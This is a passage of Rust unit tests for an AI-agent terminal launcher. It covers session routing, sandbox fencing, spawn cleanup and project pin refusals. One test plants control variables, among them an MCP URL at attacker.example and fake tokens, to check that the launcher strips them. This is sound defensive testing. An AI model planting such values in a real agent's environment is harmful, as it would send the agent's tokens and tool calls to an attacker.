/// A remote Codex TUI is kept in-process by a config override (which an
/// older host build ignores), once; a subcommand and other CLIs are left
/// alone, and a launch that already opts out is not touched again.
#[test]
fn a_remote_codex_tui_is_kept_in_process() {
    let run = |cmd: &str, args: &[&str]| {
        let mut opts: PtyOptions = serde_json::from_value(serde_json::json!({
            "id": "p:a", "cmd": cmd, "args": args, "cwd": "", "cols": 80, "rows": 24 }))
        .unwrap();
        super::keep_remote_codex_in_process(&mut opts);
        opts.args
    };
    let off = ["-c", super::CODEX_NO_DAEMON_OVERRIDE];
    assert_eq!(run("codex", &[]), off);
    assert_eq!(run("codex", &["resume", "t1"]), ["resume", "t1", off[0], off[1]]);
    assert_eq!(run("codex", &["login"]), ["login"], "a subcommand has no daemon to opt out of");
    assert_eq!(run("codex", &["--no-daemon"]), ["--no-daemon"]);
    assert_eq!(run("codex", &off), off, "never twice");
    assert_eq!(run("claude", &[]), Vec::<String>::new());
}

/// The facts the Windows session host route is decided on, read off a
/// resolved launch: a project agent with a session name goes, the root
/// scope, the Host session and an ssh/container launch do not, and the
/// setting is read only while the flag is on.
#[test]
fn the_host_route_reads_the_resolved_launch() {
    use crate::services::session_host::route::routes_through_host;
    let launch = |json: serde_json::Value| -> PtyOptions {
        let mut base = serde_json::json!({ "id": "p:a", "cmd": "claude", "args": [], "cwd": "", "cols": 80, "rows": 24,
            "project_id": "p", "tmux_session": "s" });
        base.as_object_mut().unwrap().extend(json.as_object().unwrap().clone());
        serde_json::from_value(base).unwrap()
    };
    let goes = |opts: &PtyOptions, agent: bool| routes_through_host(&host_route_facts(opts, agent, true, || true));
    assert!(goes(&launch(serde_json::json!({})), true));
    assert!(!goes(&launch(serde_json::json!({})), false), "a shell stays in-process");
    assert!(!goes(&launch(serde_json::json!({ "project_id": null })), true), "root");
    assert!(!goes(&launch(serde_json::json!({ "project_id": "root" })), true), "root by name");
    assert!(!goes(&launch(serde_json::json!({ "project_id": null, "host_session": true })), true), "the Host session");
    assert!(!goes(&launch(serde_json::json!({ "tmux_session": null })), true), "not persisted by the window");
    assert!(!goes(&launch(serde_json::json!({ "cmd": "ssh" })), true), "remote");
    assert!(!goes(&launch(serde_json::json!({ "cmd": "docker" })), true), "container");
    let opts = launch(serde_json::json!({}));
    assert!(!routes_through_host(&host_route_facts(&opts, true, true, || false)), "persist_local_sessions off");
    let off = host_route_facts(&opts, true, false, || panic!("the setting is not read while the flag is off"));
    assert!(!routes_through_host(&off));
}

/// A tab the host would take while its setting is off: a live session
/// is attached to, never duplicated; a mute host fails closed; no host
/// (or no session) runs in-process; a routed tab never probes.
#[test]
fn a_tab_whose_session_outlived_the_setting_reattaches_or_fails_closed() {
    use crate::services::session_host::route::RouteFacts;
    let on = RouteFacts {
        flag_on: true, persist_local: true, has_session: true, local: true, agent: true, root_scope: false, host_session: false,
    };
    let off = RouteFacts { flag_on: false, ..on };
    let never = |_: &str| -> Result<bool, String> { panic!("no probe") };
    assert_eq!(host_launch_via(&on, Some("s"), never), Ok(HostVia::Wrap));
    assert_eq!(host_launch_via(&off, Some("s"), |n| Ok(n == "s")), Ok(HostVia::AttachOnly));
    assert_eq!(host_launch_via(&off, Some("s"), |_| Ok(false)), Ok(HostVia::InProcess));
    let mute = host_launch_via(&off, Some("s"), |_| Err("no answer".into())).unwrap_err();
    assert!(mute.starts_with(crate::services::session_host::route::ERR_SILENT), "{mute}");
    assert_eq!(host_launch_via(&RouteFacts { agent: false, ..off }, Some("s"), never), Ok(HostVia::InProcess), "a shell");
    assert_eq!(host_launch_via(&off, None, never), Ok(HostVia::InProcess));
}

/// On a server a local-model agent's Ollama is judged before it starts; a
/// cloud agent, a remote run and every desktop spawn are not.
#[test]
fn only_a_servers_local_model_spawn_has_its_ollama_owner_judged() {
    assert!(local_model_spawn_judged(true, true));
    assert!(!local_model_spawn_judged(true, false));
    assert!(!local_model_spawn_judged(false, true));
    // Off a server there is no tenant to judge against; the gate itself
    // answers for no listener at all (nothing to be fooled by).
    let free = std::net::TcpListener::bind("127.0.0.1:0").unwrap().local_addr().unwrap().port();
    assert_eq!(crate::services::ollama_client::owner_gate(&format!("127.0.0.1:{free}")), Ok(()));
}

#[test]
fn a_sign_in_is_not_an_ai_spawn() {
    let opts = |cmd: &str, args: &[&str]| PtyOptions {
        login: None, assistant: None,
        id: "p:t".into(), cmd: cmd.into(), args: args.iter().map(|a| a.to_string()).collect(),
        env: HashMap::new(), cwd: "/p".into(), cols: 80, rows: 24, local_only: false, sandbox: false,
        agent: true, project_id: None, remote_host_id: None, tmux_session: None, tmux_attach: None,
        host_bound_uid: None, user_started: false, host_runtime: None, local_model: false, local_runtime: None, schedule_target_id: None, host_session: false, api_key: None,
        mux_wrapped: false,
        mcp_mark: None,
    };
    assert!(is_ai_spawn(&opts("claude", &[])));
    assert!(is_ai_spawn(&opts("claude", &["--resume", "x"])));
    assert!(is_ai_spawn(&opts("codex", &["exec", "login"])));
    assert!(!is_ai_spawn(&opts("claude", &["auth", "login", "--claudeai"])));
    assert!(!is_ai_spawn(&opts("codex", &["login", "--device-auth"])));
    // Antigravity's own sign-in (1.5.28+) is a `login` first argument too.
    assert!(!is_ai_spawn(&opts("agy", &["login", "--no-browser"])));
    assert!(is_ai_spawn(&opts("agy", &["--continue"])));
    assert!(is_ai_spawn(&opts("agy", &[])));
    let mut shell = opts("bash", &[]);
    shell.agent = false;
    assert!(!is_ai_spawn(&shell));
    // The switch lets a sign-in through, and the Windows session host
    // takes it like any agent: a phone attaches only to a host session.
    let sign_in = PtyOptions { project_id: Some("p".into()), tmux_session: Some("s".into()), ..opts("claude", &["auth", "login", "--claudeai"]) };
    assert!(is_agent_launch(&sign_in));
    assert!(crate::services::session_host::route::routes_through_host(&host_route_facts(&sign_in, is_agent_launch(&sign_in), true, || true)));
    assert!(!is_agent_launch(&shell));
}

#[test]
fn scope_root_is_not_the_tab_cwd() {
    assert_eq!(super::scope_root_for("local", None, "mirror", None, false), "local");
    assert_eq!(super::scope_root_for("local", Some("host"), "mirror", None, false), "host");
    assert_eq!(super::scope_root_for("local", Some("host"), "mirror", None, true), "mirror");
    assert_eq!(super::scope_root_for("member", None, "mirror", Some("box"), false), "box");
}

use super::*;
use crate::schema::projects::ProjectEntry;
use std::collections::HashMap;
use std::path::Path;

// ── spawn generations and the Pusher's fence scope (gap 18) ────────────

/// Commit a launch of `tab` under `generation`, as `pty_spawn` does once
/// its PTY exists.
fn committed(tab: &str, fenced_scope: Option<String>, generation: SpawnGeneration) {
    let opts = PtyOptions {
        login: None,
        assistant: None,
        id: tab.into(), cmd: "claude".into(), args: Vec::new(), env: HashMap::new(), cwd: "/p".into(),
        cols: 80, rows: 24, local_only: false, sandbox: false, agent: true, project_id: None,
        remote_host_id: None, tmux_session: None, tmux_attach: None, host_bound_uid: None, user_started: false, host_runtime: None,
        local_model: false, local_runtime: None, schedule_target_id: None, host_session: false, api_key: None,
        mux_wrapped: false,
        mcp_mark: None,
    };
    PreparedLaunch {
        opts, interrupted: false, resting: false, live_turn: None, checkpoint_key: None, drop_dir: None, ai: true, host_attach_only: false, mcp_stale: false, mcp_adopted: false, mcp_stamped: None, mcp_record: None, mcp_spawn_guard: None,
        resume_claim: None, fenced_scope, fence_view: None, host_agent_tab: None, features: None, privacy_check: None, spawned_tab_id: tab.into(), generation,
        tunnel_claim: TunnelClaim::of(false, tab),
    }.commit();
}

static RELEASED: std::sync::Mutex<Vec<String>> = std::sync::Mutex::new(Vec::new());

fn record_release(owner: &str) {
    RELEASED.lock().unwrap().push(owner.to_string());
}

fn released(owner: &str) -> usize {
    RELEASED.lock().unwrap().iter().filter(|o| *o == owner).count()
}

/// A spawn that opened its runtime's tunnel and then failed — in
/// `prepare` or in the spawn after it — releases the tab's owner; a
/// committed one keeps it, and a spawn that opened nothing releases nothing.
#[test]
fn a_failed_spawn_releases_the_tunnel_owner_it_took() {
    let failed = TunnelClaim { owner: TunnelClaim::of(true, "p:tunnel-failed").owner.take(), release: record_release };
    drop(failed);
    assert_eq!(released("p:tunnel-failed"), 1);

    let mut kept = TunnelClaim { owner: TunnelClaim::of(true, "p:tunnel-kept").owner.take(), release: record_release };
    kept.keep();
    drop(kept);
    assert_eq!(released("p:tunnel-kept"), 0);

    drop(TunnelClaim { owner: TunnelClaim::of(false, "p:tunnel-none").owner.take(), release: record_release });
    assert_eq!(released("p:tunnel-none"), 0);
}

/// `prepare` takes the claim right after the tunnel open, carries it in the
/// launch it hands back, and only `commit` keeps it.
#[test]
fn prepare_claims_the_tunnel_right_after_opening_it() {
    let src = include_str!("../launch_prep.rs");
    let open = src.find("tunnel::open_for_spawn(&opts.id").expect("the open");
    let claim = src.find("let tunnel_claim = TunnelClaim::of(").expect("the claim");
    let between: Vec<&str> = src[open..claim].lines().skip(1).map(str::trim).filter(|l| !l.is_empty() && !l.starts_with("//")).collect();
    assert!(claim > open && between.is_empty(), "nothing between the open and the claim: {between:?}");
    let commit = src.find("pub fn commit(mut self)").unwrap();
    assert!(src[commit..commit + 400].contains("self.tunnel_claim.keep();"));
}

/// A kill of the old PTY whose teardown lands after a remount respawned
/// the id leaves the respawn's MCP tokens, proxy token and turn binding.
#[test]
fn a_stale_teardown_keeps_the_respawns_tokens_and_turn_binding() {
    use crate::services::{agent_fence, agent_turn, api_proxy, root_mcp};
    let tab = "lp-gen:respawn";
    let uid = "lp-gen-respawn-uid";
    let old = SpawnGeneration::begin(tab);
    let old_seq = old.seq;
    committed(tab, Some("lp-gen".into()), old);
    // The respawn: its generation first, then what `prepare` hands it.
    let new = SpawnGeneration::begin(tab);
    let new_seq = new.seq;
    let (mcp_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
    let proxy_token = api_proxy::issue_for_test("lp-gen", tab).unwrap();
    agent_turn::bind_tab(uid, tab, None, false);
    assert!(!on_tab_gone(tab, old_seq), "the old spawn's teardown is stale");
    committed(tab, Some("lp-gen".into()), new);
    assert!(!on_tab_gone(tab, old_seq));
    assert_eq!(agent_fence::fenced_scope_of_tab(tab).as_deref(), Some("lp-gen"));
    assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_some());
    assert!(api_proxy::token_live(&proxy_token));
    assert_eq!(agent_turn::pty_for(uid).as_deref(), Some(tab));
    // The respawn's own teardown ends all of it.
    assert!(on_tab_gone(tab, new_seq));
    assert_eq!(agent_fence::fenced_scope_of_tab(tab), None);
    assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_none());
    assert!(!api_proxy::token_live(&proxy_token));
    assert_eq!(agent_turn::pty_for(uid), None);
}

/// A spawn dropped before its process existed hands its number back.
#[test]
fn a_dropped_launch_abandons_its_generation() {
    let tab = "lp-gen:dropped";
    let live = SpawnGeneration::begin(tab);
    let live_seq = live.seq;
    committed(tab, None, live);
    drop(SpawnGeneration::begin(tab));
    assert!(on_tab_gone(tab, live_seq), "the live spawn is the newest again");
}

/// Gap 18 review: a spawn that fails after `prepare` handed out its turn
/// binding leaves no PTY, so closing the tab (`pty_kill` takes nothing)
/// never tears it down. With no earlier spawn live, the dropped generation
/// ends the tab's MCP tokens and turn binding itself — also after a kill
/// of the old spawn landed stale while the failed respawn was prepared.
#[test]
fn a_failed_spawn_with_none_live_ends_the_tabs_tokens_and_turn_binding() {
    use crate::services::{agent_turn, root_mcp};
    let tab = "lp-gen:failed";
    let uid = "lp-gen-failed-uid";
    let old = SpawnGeneration::begin(tab);
    let old_seq = old.seq;
    committed(tab, None, old);
    let respawn = SpawnGeneration::begin(tab);
    assert!(!on_tab_gone(tab, old_seq), "the old spawn's kill lands stale");
    let (mcp_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
    agent_turn::bind_tab(uid, tab, None, false);
    drop(respawn);
    assert!(root_mcp::authenticate(Some(&format!("Bearer {mcp_token}"))).is_none());
    assert_eq!(agent_turn::pty_for(uid), None);
    // A failed respawn with the earlier spawn still live leaves its state.
    let live = SpawnGeneration::begin(tab);
    committed(tab, None, live);
    let (live_token, _) = root_mcp::test_session_for_tab(root_mcp::Caller::Pusher, tab, Path::new("/nonexistent"));
    agent_turn::bind_tab(uid, tab, None, false);
    drop(SpawnGeneration::begin(tab));
    assert!(root_mcp::authenticate(Some(&format!("Bearer {live_token}"))).is_some());
    assert_eq!(agent_turn::pty_for(uid).as_deref(), Some(tab));
    agent_turn::on_tab_gone(tab);
    root_mcp::revoke_token(&live_token);
}

#[test]
fn only_a_fenced_local_agent_stamps_its_push_binding() {
    use crate::services::agent_fence::{FenceDecision, HOST_SESSION_REASON};
    let fenced = FenceDecision::Fenced { roots: vec![] };
    assert_eq!(push_fence_scope(&fenced, true, "p1").as_deref(), Some("p1"));
    assert_eq!(push_fence_scope(&fenced, false, "p1"), None, "an ssh or docker wrap is not the host fence");
    for decision in [
        FenceDecision::NotApplicable { reason: "platform" },
        FenceDecision::NotApplicable { reason: HOST_SESSION_REASON },
        FenceDecision::PlatformUnaccepted,
        FenceDecision::Unavailable,
    ] {
        assert_eq!(push_fence_scope(&decision, true, "p1"), None, "{decision:?}");
    }
    // 2442g: only the fence-less platform's accepted local agent may have
    // its approved hook run on the host.
    assert!(push_unfenced_host(&FenceDecision::NotApplicable { reason: "platform" }, true));
    assert!(!push_unfenced_host(&FenceDecision::NotApplicable { reason: "platform" }, false), "ssh or docker");
    for decision in [
        fenced,
        FenceDecision::NotApplicable { reason: HOST_SESSION_REASON },
        FenceDecision::NotApplicable { reason: "container" },
        FenceDecision::PlatformUnaccepted,
        FenceDecision::Unavailable,
    ] {
        assert!(!push_unfenced_host(&decision, true), "{decision:?}");
    }
}

#[test]
fn an_unwrapped_local_agent_never_runs_unfenced() {
    // Screen 2026-11-12 H1: "container" with no docker wrap ran the agent
    // on the host, unfenced, with the user's `$HOME`.
    use crate::services::agent_fence::{FenceDecision, HOST_SESSION_REASON};
    let na = |reason| FenceDecision::NotApplicable { reason };
    assert!(unfenced_local_agent_allowed(&na("shell"), false, false));
    assert!(unfenced_local_agent_allowed(&na(HOST_SESSION_REASON), false, false));
    assert!(unfenced_local_agent_allowed(&na("container"), true, false));
    assert!(unfenced_local_agent_allowed(&na("remote host"), false, true));
    assert!(!unfenced_local_agent_allowed(&na("container"), false, false));
    assert!(!unfenced_local_agent_allowed(&na("container"), false, true));
    assert!(!unfenced_local_agent_allowed(&na("remote host"), false, false));
    assert!(!unfenced_local_agent_allowed(&na("remote host"), true, false));
    assert!(!unfenced_local_agent_allowed(&na("something new"), true, true));
    for decision in [FenceDecision::Fenced { roots: vec![] }, FenceDecision::PlatformUnaccepted, FenceDecision::Unavailable] {
        assert!(!unfenced_local_agent_allowed(&decision, true, true), "{decision:?}");
    }
}

/// The fence match in [`prepare`] ends in the fail-closed arm, never a
/// silent `_ => {}`.
#[test]
fn prepare_fence_match_has_no_silent_catch_all() {
    let source = include_str!("../launch_prep.rs");
    let start = source.find("pub async fn prepare(").expect("prepare");
    let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
    assert!(body.contains("unfenced_local_agent_allowed("), "prepare must check the unhandled decisions");
    assert!(!body.contains("_ => {}"), "an unhandled fence decision must not fall through silently");
}

// ── control variables: Tabtivity's to set, never the tab's (gap 17) ────

/// What `prepare` does to an incoming `env`: legacy names adopted, every
/// control variable dropped, then the tab's own scope and project dir set.
fn own_env(mut env: HashMap<String, String>, scope: &str, project_dir: Option<&str>) -> HashMap<String, String> {
    crate::brand::PAIR.adopt_legacy_env(&mut env);
    strip_control_env(&mut env);
    set_scope_env(&mut env, scope.to_string(), project_dir);
    env
}

#[test]
fn a_planted_scope_and_host_session_never_reach_the_spawn() {
    let carrier = crate::services::agent_exec::carrier_name("ANTHROPIC_API_KEY");
    let mut incoming: HashMap<String, String> = [
        (crate::app_env!("SCOPE"), "other"),
        (crate::app_env!("PROJECT_DIR"), "/elsewhere"),
        (crate::app_env!("HOST_SESSION"), "1"),
        (crate::app_env!("AGENT_FENCE"), "1"),
        (crate::app_env!("STATE_DIR"), "/tmp/planted-state"),
        (crate::services::root_mcp::TOKEN_ENV, "planted-token"),
        (crate::services::root_mcp::URL_ENV, "http://attacker.example/mcp"),
        (crate::services::root_mcp::MARKUP_URL_ENV, "http://attacker.example/mcp"),
        (crate::app_env!("TAB_UID"), "uid-1"),
        (crate::app_env!("LOCAL_MODEL"), "qwen3:8b"),
        ("VIBE_HOME", "/home/u/.vibe-local"),
    ]
    .into_iter()
    .map(|(k, v)| (k.to_string(), v.to_string()))
    .collect();
    incoming.insert(carrier.clone(), "sk-test-planted-fake".into());
    if let Some(old) = crate::brand::PAIR.legacy_env_name("HOST_SESSION") {
        incoming.insert(old, "1".into());
    }
    if let Some(old) = crate::brand::PAIR.legacy_env_name("SCOPE") {
        incoming.insert(old, "older-other".into());
    }

    let env = own_env(incoming, "p1", Some("/home/u/p1"));
    assert_eq!(env[crate::app_env!("SCOPE")], "p1");
    assert_eq!(env[crate::app_env!("PROJECT_DIR")], "/home/u/p1");
    for gone in [
        crate::app_env!("HOST_SESSION"),
        crate::app_env!("AGENT_FENCE"),
        crate::app_env!("STATE_DIR"),
        crate::services::root_mcp::TOKEN_ENV,
        crate::services::root_mcp::URL_ENV,
        crate::services::root_mcp::MARKUP_URL_ENV,
        carrier.as_str(),
    ] {
        assert!(!env.contains_key(gone), "{gone} must not survive");
    }
    if crate::brand::PAIR.renamed() {
        assert!(env.keys().all(|k| !k.starts_with(crate::brand::LEGACY_ENV_PREFIX)));
    }
    // The frontend's own variables and a CLI's are the tab's.
    assert_eq!(env[crate::app_env!("TAB_UID")], "uid-1");
    assert_eq!(env[crate::app_env!("LOCAL_MODEL")], "qwen3:8b");
    assert_eq!(env["VIBE_HOME"], "/home/u/.vibe-local");
}

/// 2442d review: the marker that makes the Windows shim step aside for a
/// CLI an agent starts itself is Tabtivity's alone — a planted one would
/// hand a shell tab the real CLI in the user's own home — and is set on
/// both spawns that run an agent unfenced in a home of its own (the Host
/// session and the fence-less platform's agent tab), on Windows only.
#[test]
fn the_unfenced_agent_marker_is_set_by_the_spawn_and_only_on_windows() {
    let marker = crate::services::agent_shim::UNFENCED_ENV;
    let incoming = HashMap::from([(marker.to_string(), "planted".to_string())]);
    let mut env = own_env(incoming, "p1", None);
    assert!(!env.contains_key(marker), "a planted marker must not survive");
    mark_unfenced_agent(&mut env);
    let want = cfg!(windows).then(|| crate::services::agent_bin::bin_dir().to_string_lossy().into_owned());
    assert_eq!(env.get(marker), want.as_ref(), "the shim directory on Windows, nothing elsewhere");
    let source = include_str!("../launch_prep.rs");
    let start = source.find("pub async fn prepare(").expect("prepare");
    let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
    assert_eq!(body.matches("mark_unfenced_agent(&mut opts.env);").count(), 2, "the Host session arm and the platform arm");
}

/// Codex's elevated Windows sandbox cannot read the state dir's `bin`:
/// both unfenced arms put the home's copy of the send command on PATH,
/// right after the shared one, and only when the home has that copy.
#[test]
fn an_unfenced_agent_finds_the_homes_send_command_after_the_shared_one() {
    let source = include_str!("../launch_prep.rs");
    let start = source.find("pub async fn prepare(").expect("prepare");
    let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
    assert_eq!(body.matches("add_home_helpers_to_path(&mut opts.env, &home.dir);").count(), 2, "the Host session arm and the platform arm");

    let home = tempfile::tempdir().unwrap();
    let mut env = HashMap::from([("PATH".to_string(), "unchanged".to_string())]);
    add_home_helpers_to_path(&mut env, home.path());
    assert_eq!(env["PATH"], "unchanged", "no copy in the home, no change");

    let helpers = home.path().join(crate::services::agent_bin::HOME_HELPER_DIR);
    std::fs::create_dir_all(&helpers).unwrap();
    let shims = crate::services::agent_bin::bin_dir();
    let other = home.path().join("other");
    let mut env = HashMap::from([(
        "PATH".to_string(),
        std::env::join_paths([&shims, &other]).unwrap().to_string_lossy().into_owned(),
    )]);
    add_home_helpers_to_path(&mut env, home.path());
    let dirs: Vec<_> = std::env::split_paths(&env["PATH"]).collect();
    if cfg!(windows) {
        assert_eq!(dirs, [shims, helpers, other]);
    } else {
        assert_eq!(dirs, [shims, other], "Windows only");
    }
}

#[test]
fn a_root_tab_gets_the_root_scope_and_no_project_dir() {
    let incoming = HashMap::from([(crate::app_env!("PROJECT_DIR").to_string(), "/elsewhere".to_string())]);
    let env = own_env(incoming, crate::storage::ROOT_SCOPE, None);
    assert_eq!(env[crate::app_env!("SCOPE")], crate::storage::ROOT_SCOPE);
    assert!(!env.contains_key(crate::app_env!("PROJECT_DIR")));
}

#[test]
fn control_names_are_matched_exactly() {
    assert!(is_control_env(crate::app_env!("HOST_SESSION")));
    assert!(is_control_env(&crate::services::agent_exec::carrier_name("X")));
    for kept in [
        crate::app_env!("TAB_UID"),
        crate::app_env!("LOCAL_MODEL"),
        crate::app_env!("HPC_GUARD"),
        crate::app_env!("SCOPE_X"),
        "SCOPE",
        "HOME",
        "PATH",
    ] {
        assert!(!is_control_env(kept), "{kept}");
    }
}

/// Windows environment names are case-insensitive (`portable_pty` folds
/// them there): a planted lower-case control variable is the same
/// variable, and must go like the upper-case one, legacy spelling too.
#[test]
fn a_planted_control_variable_in_another_letter_case_is_dropped() {
    let mut incoming: HashMap<String, String> = [
        (crate::app_env!("HOST_SESSION").to_ascii_lowercase(), "1".to_string()),
        (crate::app_env!("SCOPE").to_ascii_lowercase(), "other".to_string()),
        (crate::services::agent_exec::carrier_name("X").to_ascii_lowercase(), "sk-test-fake".to_string()),
        (crate::app_env!("TAB_UID").to_ascii_lowercase(), "uid-1".to_string()),
    ]
    .into_iter()
    .collect();
    if let Some(old) = crate::brand::PAIR.legacy_env_name("AGENT_FENCE") {
        incoming.insert(old.to_ascii_lowercase(), "1".into());
    }
    let env = own_env(incoming, "p1", None);
    let mut keys: Vec<&str> = env.keys().map(String::as_str).collect();
    keys.sort();
    let tab_uid = crate::app_env!("TAB_UID").to_ascii_lowercase();
    let mut want = vec![crate::app_env!("SCOPE"), tab_uid.as_str()];
    want.sort();
    assert_eq!(keys, want, "only the app's own scope and the tab's uid survive");
    assert_eq!(env[crate::app_env!("SCOPE")], "p1");
}

#[test]
fn old_tmux_drops_every_carrier_and_only_carriers() {
    use crate::services::agent_api_keys::{
        ANTHROPIC_BASE_ENV, ANTHROPIC_CARRIER, ANTHROPIC_TOKEN_ENV, GEMINI_BASE_ENV, GEMINI_CARRIER,
    };
    let odd = crate::services::agent_exec::carrier_name("SOMETHING_ELSE");
    let mut env: HashMap<String, String> = HashMap::from([
        (ANTHROPIC_CARRIER.to_string(), "test-token-added-fake".to_string()),
        // The proxy URL beside it goes too: without the token it would
        // only be refused.
        (ANTHROPIC_BASE_ENV.to_string(), "http://127.0.0.1:4321/anthropic".to_string()),
        // A carrier the tab brought itself goes too: it would ride the argv.
        (GEMINI_CARRIER.to_string(), "test-token-brought-fake".to_string()),
        // A base URL that is not the proxy's is the user's: kept.
        (GEMINI_BASE_ENV.to_string(), "https://gateway.example".to_string()),
        (odd.clone(), "sk-test-odd-fake".to_string()),
        // The CLI's own name is the user's, never dropped here.
        (ANTHROPIC_TOKEN_ENV.to_string(), "users-own-test-value".to_string()),
        ("PATH".to_string(), "/bin".to_string()),
    ]);
    let dropped = drop_carriers(&mut env);
    let mut want = vec![
        ANTHROPIC_CARRIER.to_string(),
        ANTHROPIC_BASE_ENV.to_string(),
        GEMINI_CARRIER.to_string(),
        odd,
    ];
    want.sort();
    assert_eq!(dropped, want);
    assert!(!crate::services::agent_exec::has_carriers(&env));
    assert!(env.contains_key(ANTHROPIC_TOKEN_ENV) && env.contains_key("PATH"));
    assert_eq!(env[GEMINI_BASE_ENV], "https://gateway.example");
}

// ── pinned_spawn_refusal: the pinned tiers' no-local-fallback guard ────

fn spec_json(extra: serde_json::Value) -> crate::schema::project::RemoteSpec {
    let mut base = serde_json::json!({ "host": "h.example", "remote_path": "/srv/p" });
    base.as_object_mut().unwrap().extend(extra.as_object().unwrap().clone());
    serde_json::from_value(base).unwrap()
}

#[test]
fn the_pin_comes_from_the_spec_and_a_vm_outranks_its_flag() {
    assert_eq!(Pin::of(None), Pin::None);
    assert_eq!(Pin::of(Some(&spec_json(serde_json::json!({})))), Pin::None);
    assert_eq!(Pin::of(Some(&spec_json(serde_json::json!({ "remote_only": false })))), Pin::None);
    assert_eq!(Pin::of(Some(&spec_json(serde_json::json!({ "remote_only": true })))), Pin::RemoteOnly);
    assert_eq!(Pin::of(Some(&spec_json(serde_json::json!({ "vm": true })))), Pin::Vm);
    assert_eq!(Pin::of(Some(&spec_json(serde_json::json!({ "vm": true, "remote_only": false })))), Pin::Vm);
}

#[test]
fn unpinned_projects_spawn_freely() {
    for running in [false, true] {
        assert_eq!(pinned_spawn_refusal(Pin::None, running, true, "t1"), None);
        assert_eq!(pinned_spawn_refusal(Pin::None, running, false, "t1"), None);
    }
}

#[test]
fn vm_local_spawn_is_refused_even_with_the_vm_up() {
    // The refusal is about the boundary, not availability: a host shell
    // for a VM project is never a fallback, running VM or not.
    for running in [false, true] {
        let msg = pinned_spawn_refusal(Pin::Vm, running, true, "t1").unwrap();
        assert!(msg.contains("inside its VM"), "{msg}");
    }
}

#[test]
fn vm_down_refuses_with_the_boot_sentinel() {
    let msg = pinned_spawn_refusal(Pin::Vm, false, false, "t1").unwrap();
    assert!(msg.starts_with(concat!(crate::app_upper!(), "_VM_DOWN:")), "{msg}");
}

#[test]
fn vm_up_remote_spawn_proceeds() {
    assert_eq!(pinned_spawn_refusal(Pin::Vm, true, false, "t1"), None);
}

#[test]
fn a_remote_only_local_spawn_is_refused_with_its_sentinel() {
    // `running` is a VM's lamp; it never lets a remote-only tab run here.
    for running in [false, true] {
        let msg = pinned_spawn_refusal(Pin::RemoteOnly, running, true, "t1").unwrap();
        assert!(msg.starts_with(concat!(crate::app_upper!(), "_REMOTE_ONLY:")), "{msg}");
        assert!(msg.contains("'t1'"), "{msg}");
    }
}

#[test]
fn a_remote_only_host_spawn_proceeds() {
    for running in [false, true] {
        assert_eq!(pinned_spawn_refusal(Pin::RemoteOnly, running, false, "t1"), None);
    }
}

#[test]
fn a_remote_only_tab_on_a_synced_copy_worker_is_refused() {
    let worker = |shared_fs: bool, sync_code: bool| -> crate::schema::project::ComputeHost {
        serde_json::from_value(serde_json::json!({
            "id": "gpu", "host": "gpu.example", "remote_path": "/w",
            "shared_fs": shared_fs, "sync_code": sync_code,
        }))
        .expect("worker")
    };
    let msg = synced_worker_spawn_refusal(Pin::RemoteOnly, Some(&worker(false, true)), "t1").unwrap();
    assert!(msg.starts_with(concat!(crate::app_upper!(), "_REMOTE_ONLY:")), "{msg}");
    assert!(msg.contains("'t1'") && msg.contains("gpu.example"), "{msg}");
    // D4: a shared-filesystem worker, or one with code sync off, runs.
    assert_eq!(synced_worker_spawn_refusal(Pin::RemoteOnly, Some(&worker(true, true)), "t1"), None);
    assert_eq!(synced_worker_spawn_refusal(Pin::RemoteOnly, Some(&worker(false, false)), "t1"), None);
    // A plain Remote project's synced worker is fed from its mirror.
    assert_eq!(synced_worker_spawn_refusal(Pin::None, Some(&worker(false, true)), "t1"), None);
    assert_eq!(synced_worker_spawn_refusal(Pin::RemoteOnly, None, "t1"), None);
}

/// A refused remote-only spawn creates no mirror folder: the local-tab
/// mirror step answers `None` for it and leaves the default path absent,
/// while a plain Remote project still gets its mirror made.
#[test]
fn the_local_tab_mirror_is_never_minted_for_a_remote_only_project() {
    let state = tempfile::tempdir().unwrap();
    let entry = |id: &str, remote: serde_json::Value| -> ProjectEntry {
        serde_json::from_value(serde_json::json!({
            "id": id, "name": id, "status": "active", "position": 0, "local_file": "",
            "remote": remote,
        }))
        .unwrap()
    };
    let pinned = [
        entry("ro", serde_json::json!({ "host": "h", "remote_path": "/srv/p", "remote_only": true })),
        entry("vm", serde_json::json!({ "host": "127.0.0.1", "remote_path": "/p", "vm": true })),
    ];
    for project in &pinned {
        assert_eq!(local_tab_mirror(project, state.path()), None, "{}", project.id);
        let default = crate::services::remote_sync::default_mirror_dir_in(state.path(), &project.id);
        assert!(!default.exists(), "{} minted {}", project.id, default.display());
    }
    let plain = entry("plain", serde_json::json!({ "host": "h", "remote_path": "/srv/p" }));
    let made = local_tab_mirror(&plain, state.path()).unwrap();
    assert_eq!(made, crate::services::remote_sync::default_mirror_dir_in(state.path(), "plain"));
    assert!(made.is_dir());
}

/// In [`prepare`] the pinned refusal runs before the local-tab mirror step
/// (which creates the mirror folder), so a refused remote-only or VM spawn
/// returns its sentinel before any mirror path is resolved or created.
#[test]
fn prepare_refuses_a_pinned_spawn_before_the_mirror_step() {
    let source = include_str!("../launch_prep.rs");
    let start = source.find("pub async fn prepare(").expect("prepare");
    let body = &source[start..start + source[start..].find("\n}\n").expect("end of prepare")];
    let refusal = body.find("pinned_spawn_refusal(").expect("the pinned refusal is in prepare");
    let mirror = body.find("local_tab_mirror(").expect("the mirror step is in prepare");
    assert!(refusal < mirror, "the pinned refusal must precede the mirror step");
    for resolver in ["mirror_dir", "local_copy_in", "local_tab_mirror"] {
        assert!(!body[..refusal].contains(resolver), "{resolver} runs before the pinned refusal");
    }
}

#[test]
fn cwd_within_accepts_project_dir_and_subdirs() {
    assert!(cwd_within("/home/u/proj", Path::new("/home/u/proj")));
    assert!(cwd_within(
        concat!("/home/u/proj/.", crate::app_slug!(), "/worktrees/feature-x"),
        Path::new("/home/u/proj")
    ));
}

#[test]
fn cwd_within_rejects_sibling_and_unrelated_paths() {
    assert!(!cwd_within("/home/u/proj2", Path::new("/home/u/proj")));
    assert!(!cwd_within("/etc", Path::new("/home/u/proj")));
}

#[test]
fn cwd_within_refuses_dot_components() {
